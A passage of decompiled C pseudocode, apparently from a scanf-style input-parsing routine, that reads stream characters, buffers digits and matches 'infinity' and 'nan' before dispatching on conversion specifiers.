              uVar47 = 0x65;
              uVar21 = 1;
              iVar16 = -1;
            }
            else {
              iVar16 = iVar16 + -1;
              if (*(int *)(*(undefined **)pauVar53[7] + uVar21 * 4) == 0x78) {
                pauVar58 = local_6a0;
                pauVar57 = local_698;
                iVar19 = iVar16;
                if (iVar16 == 0) goto switchD_0042044c_default;
LAB_00424978:
                if (local_4a0 == local_498) {
                  local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar15);
                  local_700 = pauVar53;
                  FUN_0041ff80(&local_4a0,uVar15);
                  pauVar53 = local_700;
                  uVar15 = (uint)local_6f0;
                }
                else {
                  (*local_4a0)[0] = (byte)uVar15;
                  local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
                }
                local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 & 0xffffffffffffff7f | 0x800);
                if (uVar15 == 0xffffffff) {
                  *(int *)local_6b0[5] = local_6d4;
                  uVar15 = 0xffffffff;
                }
                else {
                  pbVar43 = *(undefined **)((long)*pauVar46 + 8);
                  if (pbVar43 < *(byte **)pauVar46[1]) {
                    *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
                    uVar15 = (uint)*pbVar43;
                  }
                  else {
                    local_6f0 = pauVar53;
                    uVar15 = FUN_0042e8ac(pauVar46);
                    pauVar53 = local_6f0;
                    if (uVar15 == 0xffffffff) {
                      local_6d4 = *(int *)local_6b0[5];
                      goto LAB_004249d8;
                    }
                  }
                  pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
                }
LAB_004249d8:
                iVar16 = iVar19 + -1;
                if (iVar19 < 1) {
                  iVar16 = -1;
                }
                uVar47 = 0x70;
                uVar21 = 0;
              }
              else {
                uVar47 = 0x65;
                uVar21 = 1;
              }
            }
          }
          else {
            uVar47 = 0x65;
            uVar21 = 0;
          }
          if (local_4a0 != (undefined1 (*) [16])0x0) {
            uVar48 = 0;
            local_740 = (undefined1 (*) [16])
                        (CONCAT44(local_740._4_4_,(uint)local_6c0) & 0xffffffff00000800);
            local_6f0 = (undefined1 (*) [16])((ulong)local_6f0 & 0xffffffff00000000);
            local_700 = (undefined1 (*) [16])CONCAT44(local_700._4_4_,uVar18);
            uVar54 = (ulong)uVar15;
            pauVar23 = local_748;
            local_720 = pauVar41;
LAB_00421428:
            pauVar27 = local_490;
            uVar14 = (uint)uVar54;
            bVar37 = (byte)uVar54;
            if (uVar14 - 0x30 < 10) {
              if (local_4a0 == local_498) {
                local_728 = local_4a0;
                uVar21 = FUN_0043ba20();
                if ((uVar21 & 1) != 0) {
                  local_498 = (undefined1 (*) [16])((long)*local_490 + local_488);
                  local_4a0 = (undefined1 (*) [16])
                              ((long)local_490 + ((long)local_728 - (long)pauVar27));
                  *(byte *)((long)local_490 + ((long)local_728 - (long)pauVar27)) = bVar37;
                  goto joined_r0x00424918;
                }
                local_4a0 = (undefined1 (*) [16])0x0;
                local_498 = (undefined1 (*) [16])0x0;
                if (iVar16 == 0) goto LAB_004214ac;
              }
              else {
                (*local_4a0)[0] = bVar37;
joined_r0x00424918:
                local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
                if (iVar16 == 0) {
                  uVar21 = 1;
                  pauVar41 = local_720;
                  uVar15 = (uint)local_700;
                  uVar17 = (uint)local_6f0;
                  goto LAB_00422568;
                }
              }
              uVar21 = 1;
            }
            else {
              if (((ulong)local_6f0 & 1) == 0) {
                if (((uint)local_740 == 0) ||
                   ((*(ushort *)(*(undefined **)((long)pauVar53[6] + 8) + (long)(int)uVar14 * 2) >>
                     0xc & 1) == 0)) {
                  if (((uVar21 & 1) == 0) ||
                     ((byte)(*(undefined **)pauVar53[7])[(uVar54 & 0xff) * 4] != uVar47))
                  goto LAB_004228c8;
                  if (local_4a0 == local_498) {
                    FUN_0041ff80(&local_4a0,uVar47);
                  }
                  else {
                    (*local_4a0)[0] = (byte)uVar47;
                    local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
                  }
                  uVar54 = (ulong)local_6f0 & 0xffffffff;
                  local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,(int)uVar21);
                  uVar48 = uVar21;
                  uVar21 = uVar54;
                }
                else if (local_4a0 == local_498) {
                  FUN_0041ff80(&local_4a0,uVar54);
                  uVar21 = 1;
                }
                else {
                  (*local_4a0)[0] = bVar37;
                  uVar21 = 1;
                  local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
                }
LAB_00422514:
                if (iVar16 == 0) {
                  pauVar41 = local_720;
                  uVar15 = (uint)local_700;
                  uVar17 = (uint)local_6f0;
                  goto LAB_00422568;
                }
              }
              else {
                if ((*(byte *)((long)local_4a0[-1] + 0xf) == uVar47) &&
                   ((uVar14 - 0x2b & 0xfffffffd) == 0)) {
                  if (local_4a0 == local_498) {
                    FUN_0041ff80(&local_4a0,uVar54);
                    if (iVar16 != 0) goto LAB_0042145c;
LAB_00423ff0:
                    iVar16 = 0;
                    pauVar41 = local_720;
                    uVar15 = (uint)local_700;
                    uVar17 = (uint)local_6f0;
                    goto LAB_00422568;
                  }
                  pauVar27 = (undefined1 (*) [16])((long)*local_4a0 + 1);
                  (*local_4a0)[0] = bVar37;
                  local_4a0 = pauVar27;
                  if (iVar16 == 0) goto LAB_00423ff0;
                  goto LAB_0042145c;
                }
LAB_004228c8:
                uVar15 = (uint)(byte)(*pauVar23)[0];
                if (iVar16 < 0) {
                  if ((uVar48 & 1) == 0) {
                    iVar19 = 0x7fffffff;
LAB_00424c48:
                    if (uVar14 != uVar15) {
                      if (uVar15 == 0) goto LAB_00424f10;
                      pauVar27 = local_6e0;
                      if (((uint)local_6c0 >> 7 & 1) != 0) goto LAB_00424e2c;
                      goto LAB_00423840;
                    }
                    local_728 = (undefined1 (*) [16])CONCAT44(local_728._4_4_,uVar47);
                    pauVar41 = pauVar23;
                    do {
                      uVar14 = (uint)uVar54;
                      pauVar41 = (undefined1 (*) [16])((long)*pauVar41 + 1);
                      uVar47 = (uint)local_728;
                      if ((*pauVar41)[0] == 0) {
                        uVar15 = (uint)(byte)(*pauVar23)[0];
                        if ((*pauVar23)[0] != 0) goto LAB_00424ce8;
                        if (iVar16 < 1) goto LAB_00424d70;
                        if (iVar19 == 0) {
                          uVar48 = 1;
                          iVar16 = 0;
                          pauVar41 = local_720;
                          uVar15 = (uint)local_700;
                          uVar17 = (uint)local_6f0;
                          goto LAB_00422568;
                        }
                        uVar48 = 1;
                        iVar16 = iVar19;
                        goto LAB_0042145c;
                      }
                      if (iVar19 == 0) goto LAB_00424dd4;
                      pbVar43 = *(undefined **)((long)*pauVar46 + 8);
                      if (pbVar43 < *(byte **)pauVar46[1]) {
                        *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
                        uVar54 = (ulong)*pbVar43;
                      }
                      else {
                        uVar29 = FUN_0042e8ac(pauVar46);
                        uVar54 = uVar29 & 0xffffffff;
                        if ((int)uVar29 == -1) {
                          local_6d4 = *(int *)local_6b0[5];
                          uVar47 = (uint)local_728;
                          if ((*pauVar41)[0] != 0) goto LAB_00424dd4;
                          uVar15 = (uint)(byte)(*pauVar23)[0];
                          uVar14 = 0xffffffff;
                          if ((*pauVar23)[0] != 0) goto LAB_00424ce8;
                          if (iVar16 < 1) {
                            uVar48 = 1;
                            uVar14 = 0xffffffff;
                            pauVar41 = local_720;
                            uVar15 = (uint)local_700;
                            uVar17 = (uint)local_6f0;
                            if (iVar16 != 0) goto LAB_00422548;
                            goto LAB_00422568;
                          }
                          uVar48 = 1;
                          iVar16 = iVar19;
                          goto LAB_00422548;
                        }
                      }
                      pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
                      iVar19 = iVar19 + -1;
                      uVar14 = (uint)uVar54;
                    } while ((byte)(*pauVar41)[0] == uVar14);
                    uVar47 = (uint)local_728;
                    if ((byte)(*pauVar41)[0] == 0) {
                      uVar15 = (uint)(byte)(*pauVar23)[0];
LAB_00424f10:
                      if (uVar15 != 0) {
LAB_00424ce8:
                        local_760 = (undefined1 (*) [16])CONCAT44(local_760._4_4_,uVar47);
                        local_768 = pauVar46;
                        local_728 = pauVar23;
                        do {
                          pauVar27 = local_490;
                          pauVar46 = local_4a0;
                          if (local_4a0 == local_498) {
                            if (local_4a0 != (undefined1 (*) [16])0x0) {
                              uVar48 = FUN_0043ba20();
                              if ((uVar48 & 1) == 0) {
                                local_4a0 = (undefined1 (*) [16])0x0;
                                local_498 = (undefined1 (*) [16])0x0;
                              }
                              else {
                                local_498 = (undefined1 (*) [16])((long)*local_490 + local_488);
                                local_4a0 = (undefined1 (*) [16])
                                            ((long)local_490 + ((long)pauVar46 - (long)pauVar27) + 1
                                            );
                                *(byte *)((long)local_490 + ((long)pauVar46 - (long)pauVar27)) =
                                     (byte)uVar15;
                              }
                            }
                          }
                          else {
                            (*local_4a0)[0] = (byte)uVar15;
                            local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
                          }
                          pauVar23 = (undefined1 (*) [16])((long)*pauVar23 + 1);
                          uVar15 = (uint)(byte)(*pauVar23)[0];
                        } while ((*pauVar23)[0] != 0);
                        pauVar23 = local_728;
                        pauVar46 = local_768;
                        uVar47 = (uint)local_760;
                      }
                      if (0 < iVar16) {
                        iVar16 = iVar19;
                      }
LAB_00424d70:
                      uVar48 = 1;
                      goto LAB_00422514;
                    }
LAB_00424dd4:
                    uVar14 = (uint)uVar54;
                    if (((uint)local_6c0 >> 7 & 1) == 0) goto LAB_00423840;
                    lVar28 = (long)pauVar41 - (long)pauVar23;
                    lVar51 = 0;
                    pauVar27 = local_6e0;
                    if (lVar28 < 1) {
                      if (pauVar41 != pauVar23) goto LAB_00423840;
LAB_00424e2c:
                      uVar14 = (uint)uVar54;
                      if (-1 < iVar19 && (byte)(*pauVar27)[0] == uVar14) {
                        local_728 = (undefined1 (*) [16])CONCAT44(local_728._4_4_,uVar47);
                        do {
                          uVar14 = (uint)uVar54;
                          pauVar27 = (undefined1 (*) [16])((long)*pauVar27 + 1);
                          if (((*pauVar27)[0] == 0) || (iVar19 == 0)) break;
                          pbVar43 = *(undefined **)((long)*pauVar46 + 8);
                          if (pbVar43 < *(byte **)pauVar46[1]) {
                            *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
                            uVar54 = (ulong)*pbVar43;
                          }
                          else {
                            uVar29 = FUN_0042e8ac(pauVar46);
                            uVar54 = uVar29 & 0xffffffff;
                            if ((int)uVar29 == -1) {
                              local_6d4 = *(int *)local_6b0[5];
                              uVar14 = 0xffffffff;
                              uVar47 = (uint)local_728;
                              goto LAB_0042384c;
                            }
                          }
                          pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
                          iVar19 = iVar19 + -1;
                          uVar14 = (uint)uVar54;
                        } while ((byte)(*pauVar27)[0] == uVar14);
                        uVar47 = (uint)local_728;
                      }
                    }
                    else {
                      do {
                        if ((*pauVar27)[0] != *(byte *)((long)*pauVar23 + lVar51)) break;
                        pauVar27 = (undefined1 (*) [16])((long)*pauVar27 + 1);
                        lVar51 = (long)pauVar27 - (long)local_6e0;
                      } while (lVar51 < lVar28);
                      if (lVar28 == lVar51) goto LAB_00424e2c;
                    }
LAB_0042384c:
                    if ((*pauVar27)[0] == 0) {
                      bVar37 = (*local_6e0)[0];
                      if (bVar37 != 0) {
                        local_768 = (undefined1 (*) [16])CONCAT44(local_768._4_4_,uVar47);
                        pauVar27 = local_6e0;
                        local_770 = pauVar46;
                        local_760 = pauVar23;
                        local_728 = pauVar53;
                        do {
                          pauVar46 = local_490;
                          pauVar53 = local_4a0;
                          if (local_4a0 == local_498) {
                            if (local_4a0 != (undefined1 (*) [16])0x0) {
                              uVar54 = FUN_0043ba20();
                              if ((uVar54 & 1) == 0) {
                                local_4a0 = (undefined1 (*) [16])0x0;
                                local_498 = (undefined1 (*) [16])0x0;
                              }
                              else {
                                local_498 = (undefined1 (*) [16])((long)*local_490 + local_488);
                                local_4a0 = (undefined1 (*) [16])
                                            ((long)local_490 + ((long)pauVar53 - (long)pauVar46) + 1
                                            );
                                *(byte *)((long)local_490 + ((long)pauVar53 - (long)pauVar46)) =
                                     bVar37;
                              }
                            }
                          }
                          else {
                            (*local_4a0)[0] = bVar37;
                            local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
                          }
                          pauVar27 = (undefined1 (*) [16])((long)*pauVar27 + 1);
                          bVar37 = (*pauVar27)[0];
                        } while (bVar37 != 0);
                        pauVar23 = local_760;
                        pauVar53 = local_728;
                        pauVar46 = local_770;
                        uVar47 = (uint)local_768;
                      }
                      if (0 < iVar16) {
                        iVar16 = iVar19;
                      }
                      goto LAB_00422514;
                    }
                  }
                  else {
                    iVar19 = 0x7fffffff;
                    if (uVar15 == 0) goto LAB_00422518;
LAB_00423840:
                    pauVar27 = local_6e0;
                    if (local_6e0 != (undefined1 (*) [16])0x0) goto LAB_0042384c;
                  }
                  pauVar41 = local_720;
                  uVar15 = (uint)local_700;
                  uVar17 = (uint)local_6f0;
                  if (uVar14 != 0xffffffff) {
                    pauVar59 = (undefined1 (*) [16])((long)pauVar59[-1] + 0xf);
                    local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
                    local_700 = pauVar53;
                    FUN_0042f3ec(pauVar46,uVar14 & 0xff);
                    uVar14 = (uint)local_6f0;
                    pauVar53 = local_700;
                  }
                  goto LAB_00422568;
                }
                iVar19 = iVar16;
                if ((uVar48 & 1) == 0) goto LAB_00424c48;
                if (uVar15 != 0) goto LAB_00423840;
                if (iVar16 == 0) {
                  pauVar41 = local_720;
                  uVar15 = (uint)local_700;
                  uVar17 = (uint)local_6f0;
                  goto LAB_00422568;
                }
              }
LAB_00422518:
              if (uVar14 == 0xffffffff) {
LAB_00422548:
                uVar14 = 0xffffffff;
                *(int *)local_6b0[5] = local_6d4;
                pauVar41 = local_720;
                uVar15 = (uint)local_700;
                uVar17 = (uint)local_6f0;
                goto LAB_00422568;
              }
            }
LAB_0042145c:
            pbVar43 = *(undefined **)((long)*pauVar46 + 8);
            if (pbVar43 < *(byte **)pauVar46[1]) {
              *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
              uVar54 = (ulong)*pbVar43;
            }
            else {
              uVar29 = FUN_0042e8ac(pauVar46);
              uVar54 = uVar29 & 0xffffffff;
              if ((int)uVar29 == -1) goto code_r0x004245c4;
            }
            pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
            iVar16 = iVar16 - (uint)(0 < iVar16);
            if (local_4a0 == (undefined1 (*) [16])0x0) goto LAB_004214ac;
            goto LAB_00421428;
          }
          goto LAB_004214ac;
        }
        if (local_498 == local_4a0) {
          local_6f0 = pauVar53;
          FUN_0041ff80(&local_4a0,uVar15);
          pauVar53 = local_6f0;
        }
        else {
          (*local_4a0)[0] = bVar37;
          local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
        }
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (iVar16 == 0) goto switchD_0042044c_default;
        pbVar43 = *(undefined **)((long)*pauVar46 + 8);
        if (pbVar43 < *(byte **)pauVar46[1]) {
          *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
          uVar21 = (ulong)*pbVar43;
          uVar48 = uVar21;
        }
        else {
          local_6f0 = pauVar53;
          uVar21 = FUN_0042e8ac(pauVar46);
          pauVar58 = local_6a0;
          pauVar57 = local_698;
          if ((uint)uVar21 == 0xffffffff) goto switchD_0042044c_default;
          uVar48 = (ulong)((uint)uVar21 & 0xff);
          pauVar53 = local_6f0;
        }
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (*(int *)(*(undefined **)pauVar53[7] + uVar48 * 4) != 0x6e)
        goto switchD_0042044c_default;
        if (iVar16 < 1) {
          if (local_498 == local_4a0) {
            iVar16 = -1;
            local_6f0 = pauVar53;
            FUN_0041ff80(&local_4a0);
            pauVar53 = local_6f0;
          }
          else {
            iVar16 = -1;
            (*local_4a0)[0] = (byte)uVar21;
            local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
          }
        }
        else {
          iVar16 = iVar16 + -1;
          if (local_498 == local_4a0) {
            local_6f0 = pauVar53;
            FUN_0041ff80(&local_4a0);
            pauVar53 = local_6f0;
          }
          else {
            (*local_4a0)[0] = (byte)uVar21;
            local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
          }
          pauVar58 = local_6a0;
          pauVar57 = local_698;
          if (iVar16 == 0) goto switchD_0042044c_default;
        }
        pbVar43 = *(undefined **)((long)*pauVar46 + 8);
        if (pbVar43 < *(byte **)pauVar46[1]) {
          *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
          uVar48 = (ulong)*pbVar43;
          uVar21 = uVar48;
        }
        else {
          local_6f0 = pauVar53;
          uVar48 = FUN_0042e8ac(pauVar46);
          uVar21 = uVar48 & 0xffffffff;
          pauVar58 = local_6a0;
          pauVar57 = local_698;
          if ((uint)uVar48 == 0xffffffff) goto switchD_0042044c_default;
          uVar48 = (ulong)((uint)uVar48 & 0xff);
          pauVar53 = local_6f0;
        }
        uVar14 = (uint)uVar21;
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (*(int *)(*(undefined **)pauVar53[7] + uVar48 * 4) != 0x66)
        goto switchD_0042044c_default;
        if (iVar16 < 1) {
          if (local_4a0 == local_498) {
            iVar16 = -1;
            local_6f0 = pauVar53;
            FUN_0041ff80(&local_4a0,uVar21);
            pauVar53 = local_6f0;
          }
          else {
            iVar16 = -1;
            (*local_4a0)[0] = (byte)uVar21;
            local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
          }
        }
        else {
          iVar16 = iVar16 + -1;
          if (local_4a0 == local_498) {
            local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
            local_700 = pauVar53;
            FUN_0041ff80(&local_4a0,uVar21);
            uVar14 = (uint)local_6f0;
            pauVar53 = local_700;
          }
          else {
            (*local_4a0)[0] = (byte)uVar21;
            local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
          }
          if (iVar16 == 0) goto LAB_00423cb0;
        }
        pbVar43 = *(undefined **)((long)*pauVar46 + 8);
        if (*(byte **)pauVar46[1] <= pbVar43) {
          local_6f0 = pauVar53;
          uVar21 = FUN_0042e8ac(pauVar46);
          uVar48 = uVar21 & 0xffffffff;
          uVar14 = (uint)uVar21;
          if (uVar14 != 0xffffffff) {
            uVar21 = (ulong)(uVar14 & 0xff);
            pauVar53 = local_6f0;
            goto LAB_00423e10;
          }
LAB_0042858c:
          local_6d4 = *(int *)local_6b0[5];
          pauVar53 = local_6f0;
          goto LAB_00423cb0;
        }
        *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
        uVar21 = (ulong)*pbVar43;
        uVar48 = uVar21;
LAB_00423e10:
        uVar14 = (uint)uVar48;
        if (*(int *)(*(undefined **)pauVar53[7] + uVar21 * 4) != 0x69) goto LAB_0042482c;
        if (iVar16 < 1) {
          if (local_4a0 == local_498) {
            iVar16 = -1;
            local_6f0 = pauVar53;
            FUN_0041ff80(&local_4a0,uVar48);
            pauVar53 = local_6f0;
          }
          else {
            iVar16 = -1;
            (*local_4a0)[0] = (byte)uVar48;
            local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
          }
        }
        else {
          iVar16 = iVar16 + -1;
          if (local_4a0 == local_498) {
            local_6f0 = pauVar53;
            FUN_0041ff80(&local_4a0,uVar48);
            pauVar53 = local_6f0;
          }
          else {
            (*local_4a0)[0] = (byte)uVar48;
            local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
          }
          pauVar58 = local_6a0;
          pauVar57 = local_698;
          if (iVar16 == 0) goto switchD_0042044c_default;
        }
        pbVar43 = *(undefined **)((long)*pauVar46 + 8);
        if (pbVar43 < *(byte **)pauVar46[1]) {
          *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
          uVar21 = (ulong)*pbVar43;
        }
        else {
          local_6f0 = pauVar53;
          uVar21 = FUN_0042e8ac(pauVar46);
          pauVar53 = local_6f0;
          pauVar58 = local_6a0;
          pauVar57 = local_698;
          if ((int)uVar21 == -1) goto switchD_0042044c_default;
        }
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (*(int *)(*(undefined **)pauVar53[7] + (uVar21 & 0xff) * 4) != 0x6e)
        goto switchD_0042044c_default;
        iVar19 = iVar16 + -1;
        if (iVar16 < 1) {
          iVar19 = -1;
        }
        if (local_4a0 == local_498) {
          local_6f0 = pauVar53;
          FUN_0041ff80(&local_4a0,uVar21 & 0xffffffff);
          pauVar53 = local_6f0;
        }
        else {
          (*local_4a0)[0] = (byte)uVar21;
          local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
        }
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (iVar19 == 0) goto switchD_0042044c_default;
        pbVar43 = *(undefined **)((long)*pauVar46 + 8);
        if (pbVar43 < *(byte **)pauVar46[1]) {
          *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
          uVar21 = (ulong)*pbVar43;
        }
        else {
          local_6f0 = pauVar53;
          uVar21 = FUN_0042e8ac(pauVar46);
          pauVar53 = local_6f0;
          pauVar58 = local_6a0;
          pauVar57 = local_698;
          if ((int)uVar21 == -1) goto switchD_0042044c_default;
        }
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (*(int *)(*(undefined **)pauVar53[7] + (uVar21 & 0xff) * 4) != 0x69)
        goto switchD_0042044c_default;
        iVar16 = iVar19 + -1;
        if (iVar19 < 1) {
          iVar16 = -1;
        }
        if (local_4a0 == local_498) {
          local_6f0 = pauVar53;
          FUN_0041ff80(&local_4a0,uVar21 & 0xffffffff);
          pauVar53 = local_6f0;
        }
        else {
          (*local_4a0)[0] = (byte)uVar21;
          local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
        }
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (iVar16 == 0) goto switchD_0042044c_default;
        pbVar43 = *(undefined **)((long)*pauVar46 + 8);
        if (pbVar43 < *(byte **)pauVar46[1]) {
          *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
          uVar21 = (ulong)*pbVar43;
        }
        else {
          local_6f0 = pauVar53;
          uVar21 = FUN_0042e8ac(pauVar46);
          pauVar53 = local_6f0;
          pauVar58 = local_6a0;
          pauVar57 = local_698;
          if ((int)uVar21 == -1) goto switchD_0042044c_default;
        }
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (*(int *)(*(undefined **)pauVar53[7] + (uVar21 & 0xff) * 4) != 0x74)
        goto switchD_0042044c_default;
        iVar19 = iVar16 + -1;
        if (iVar16 < 1) {
          iVar19 = -1;
        }
        if (local_4a0 == local_498) {
          local_6f0 = pauVar53;
          FUN_0041ff80(&local_4a0,uVar21 & 0xffffffff);
          pauVar53 = local_6f0;
        }
        else {
          (*local_4a0)[0] = (byte)uVar21;
          local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
        }
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (iVar19 == 0) goto switchD_0042044c_default;
        pbVar43 = *(undefined **)((long)*pauVar46 + 8);
        if (pbVar43 < *(byte **)pauVar46[1]) {
          *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
          uVar48 = (ulong)*pbVar43;
        }
        else {
          local_6f0 = pauVar53;
          uVar21 = FUN_0042e8ac(pauVar46);
          uVar48 = uVar21 & 0xffffffff;
          pauVar53 = local_6f0;
          pauVar58 = local_6a0;
          pauVar57 = local_698;
          if ((int)uVar21 == -1) goto switchD_0042044c_default;
        }
        uVar14 = (uint)uVar48;
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (*(int *)(*(undefined **)pauVar53[7] + (uVar48 & 0xff) * 4) != 0x79)
        goto switchD_0042044c_default;
        pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 7);
        if (local_4a0 != local_498) {
          pauVar23 = (undefined1 (*) [16])((long)*local_4a0 + 1);
          (*local_4a0)[0] = (byte)uVar48;
          local_4a0 = pauVar23;
          goto LAB_004225b8;
        }
        local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
        local_700 = pauVar53;
        FUN_0041ff80(&local_4a0,uVar48);
      }
      uVar14 = (uint)local_6f0;
      pauVar23 = local_4a0;
      pauVar53 = local_700;
      goto LAB_004225b8;
    }
    local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
    local_700 = pauVar53;
    uVar15 = FUN_0042e8ac(pauVar46);
    pauVar53 = local_700;
    uVar14 = (uint)local_6f0;
    if (uVar15 != 0xffffffff) goto LAB_004212d0;
    goto LAB_00421530;
  case 0x43:
    if ((uint)local_720 != 0xffffffff) {
      if (((uint)local_6c0 >> 3 & 1) != 0) {
        uVar21 = 8;
        goto LAB_00420cfc;
      }
LAB_00420bfc:
      uVar21 = (ulong)((uint)local_6c0 & 0x2100);
      uVar18 = local_670._8_4_;
      pauVar58 = local_6a0;
      pauVar57 = local_698;
      if (((ulong)local_6c0 & 0x2100) == 0) {
        if ((uint)local_6f8 != 0) {
          local_640 = *local_710;
          uStack_6e8 = *(ulong *)(local_710[1] + 8);
          local_6f0 = *(undefined1 (**) [16])local_710[1];
          local_630 = local_710[1];
          plVar24 = local_640._0_8_;
          uVar48 = uStack_6e8 & 0xffffffff;
          iVar16 = (uint)local_6f8 + -1;
          uVar15 = (uint)uStack_6e8;
          if (iVar16 == 0) goto LAB_00425e64;
          bVar13 = false;
          do {
            plVar30 = plVar24;
            if (-1 < (int)uVar48) goto LAB_00425e34;
            uVar17 = (int)uVar48 + 8;
            uVar48 = (ulong)uVar17;
            if (0 < (int)uVar17) {
              iVar16 = iVar16 + -1;
              plVar30 = (long *)((long)plVar24 + 0xfU & 0xfffffffffffffff8);
              bVar13 = true;
              if (iVar16 == 0) goto LAB_00429910;
              goto LAB_00425e34;
            }
            iVar16 = iVar16 + -1;
            bVar13 = true;
          } while (iVar16 != 0);
          bVar34 = false;
          goto LAB_00425e54;
        }
        if ((int)local_670._8_4_ < 0) {
          local_670._8_4_ = local_670._8_4_ + 8;
          if (0 < (int)local_670._8_4_) goto LAB_00423b74;
          plVar24 = (long *)(lStack_678 + (int)uVar18);
        }
        else {
LAB_00423b74:
          plVar24 = local_680;
          local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
        }
        goto LAB_00423b84;
      }
      if ((uint)local_6f8 != 0) {
        local_640 = *local_710;
        uStack_6c8 = *(ulong *)(local_710[1] + 8);
        local_630 = local_710[1];
        plVar24 = local_640._0_8_;
        uVar21 = uStack_6c8 & 0xffffffff;
        iVar16 = (uint)local_6f8 + -1;
        uVar15 = (uint)uStack_6c8;
        if (iVar16 == 0) goto LAB_00424430;
        bVar13 = false;
        do {
          plVar30 = plVar24;
          if (-1 < (int)uVar21) goto LAB_00424400;
          uVar17 = (int)uVar21 + 8;
          uVar21 = (ulong)uVar17;
          if (0 < (int)uVar17) {
            iVar16 = iVar16 + -1;
            plVar30 = (long *)((long)plVar24 + 0xfU & 0xfffffffffffffff8);
            bVar13 = true;
            if (iVar16 == 0) goto LAB_004251f0;
            goto LAB_00424400;
          }
          iVar16 = iVar16 + -1;
          bVar13 = true;
        } while (iVar16 != 0);
        bVar34 = false;
        goto LAB_00424420;
      }
      if ((int)local_670._8_4_ < 0) {
        local_670._8_4_ = local_670._8_4_ + 8;
        if (0 < (int)local_670._8_4_) goto LAB_00420c30;
        plVar24 = (long *)(lStack_678 + (int)uVar18);
      }
      else {
LAB_00420c30:
        plVar24 = local_680;
        local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
      }
      goto LAB_00420c40;
    }
    if (((uint)local_6c0 >> 3 & 1) == 0) {
      uVar14 = 1;
      goto LAB_00420bfc;
    }
    uVar21 = 8;
    uVar14 = 1;
    goto LAB_00420cfc;
  case 0x53:
code_r0x00429bfc:
    uVar21 = 8;
    if (((ulong)local_6c0 & 8) == 0) goto LAB_00420a08;
    goto LAB_00420afc;
  case 0x58:
  case 0x78:
    uVar15 = 0x10;
    break;
  case 0x5b:
code_r0x00421b40:
    goto LAB_00421b44;
  case 0x62:
    uVar15 = 2;
    break;
  case 99:
    goto code_r0x00421930;
  case 100:
    local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 | 0x40);
  case 0x75:
    uVar15 = 10;
    break;
  case 0x69:
    uVar15 = 0;
    local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 | 0x40);
    break;
  case 0x6e:
    goto code_r0x004218c8;
  case 0x6f:
    uVar15 = 8;
    break;
  case 0x70:
    uVar15 = 0x10;
    local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 & 0xfffffffffffffff9 | 0x1001);
    break;
  case 0x73:
    if (((ulong)local_6c0 & 1) != 0) goto code_r0x00429bfc;
    pauVar56 = local_700;
    uVar15 = (uint)local_6f0;
    if (((uint)local_6c0 >> 3 & 1) == 0) goto LAB_004264c4;
    bVar13 = true;
    local_6f8 = local_740;
    pauVar59 = pauVar23;
    goto LAB_004265c8;
  default:
    goto switchD_0042044c_default;
  }
LAB_0042155c:
  pbVar43 = *(undefined **)((long)*pauVar46 + 8);
  if (pbVar43 < *(byte **)pauVar46[1]) {
    *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
    uVar48 = (ulong)*pbVar43;
  }
  else {
    local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
    local_700 = pauVar53;
    uVar21 = FUN_0042e8ac(pauVar46);
    uVar48 = uVar21 & 0xffffffff;
    pauVar53 = local_700;
    uVar14 = (uint)local_6f0;
    if ((int)uVar21 == -1) {
